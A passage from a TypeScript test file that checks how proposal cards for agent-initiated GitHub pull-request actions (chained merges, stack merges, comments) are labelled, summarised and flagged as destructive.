  const chain = buildAgentControlProposalCardModel(
    makeProposal({
      plan: {
        kind: "pullRequestAction",
        threadId: ThreadId.make("thread-target-5678"),
        pullRequest: { number: 21, url: null, title: "Part 1" },
        action: {
          kind: "mergeChain",
          method: "squash",
          deleteBranch: true,
          pullRequests: [
            {
              number: 21,
              url: "https://github.com/acme/app/pull/21",
              title: "Part 1",
              headRefName: "feature-a",
              baseRefName: "main",
              expectedHeadSha: "a".repeat(40),
            },
            {
              number: 22,
              url: null,
              title: null,
              headRefName: "feature-b",
              baseRefName: "feature-a",
              expectedHeadSha: "b".repeat(40),
            },
          ],
        },
      },
      promptSummary: "Merge 2 chained pull requests, bottom first, into main (squash)",
    }),
  );
  expect(chain.actionLabel).toBe("Merge pull request chain");
  expect(chain.targetLabel).toBe("2 pull requests into main");
  expect(chain.isDestructive).toBe(true);
  expect(chain.summary).toBe(
    "Merge 2 chained pull requests one by one into main by squash, bottom first: #21, #22.",
  );
  expect(chain.detailSections.slice(0, 2)).toEqual([
    {
      heading: "1. #21 · Part 1",
      lines: [
        "Branches: feature-a → main",
        `Exact head: ${"a".repeat(40)}`,
        "Link: https://github.com/acme/app/pull/21",
      ],
    },
    {
      heading: "2. #22",
      lines: [
        "Branches: feature-b → feature-a",
        "Retargeted onto main before #21 merges",
        `Exact head: ${"b".repeat(40)}`,
      ],
    },
  ]);
  expect(chain.detailSections[2]?.lines).toContain("Each head branch is deleted after its merge.");
});

it("shows a stack merge with its exact head and the layers it lands, as destructive", () => {
  const merge = buildAgentControlProposalCardModel(
    makeProposal({
      plan: {
        kind: "pullRequestAction",
        threadId: ThreadId.make("thread-target-5678"),
        pullRequest: {
          number: 13,
          url: "https://github.com/acme/app/pull/13",
          title: "Top layer",
        },
        action: {
          kind: "merge",
          method: "squash",
          expectedHeadSha: "a".repeat(40),
          deleteBranch: false,
          stackLayersBelow: [11, 12],
        },
      },
      promptSummary: "Merge pull request #13 with 2 stack layers below it (squash)",
    }),
  );
  expect(merge.actionLabel).toBe("Merge stack");
  expect(merge.targetLabel).toBe("#13 Top layer");
  expect(merge.isDestructive).toBe(true);
  expect(merge.summary).toBe(
    "Merge #13 by squash, landing the stack layers below it too: #11, #12.",
  );
  expect(merge.detailSections[0]?.lines).toContain(`Exact head: ${"a".repeat(40)}`);

  const comment = buildAgentControlProposalCardModel(
    makeProposal({
      plan: {
        kind: "pullRequestAction",
        threadId: ThreadId.make("thread-target-5678"),
        pullRequest: { number: 12, url: null, title: null },
        action: { kind: "comment", body: "Fixed in the latest push." },
      },
    }),
  );
  expect(comment.actionLabel).toBe("Comment on pull request");
  expect(comment.isDestructive).toBe(false);
  expect(comment.detailSections[1]).toEqual({
    heading: "Comment",
    lines: ["Fixed in the latest push."],
  });
});
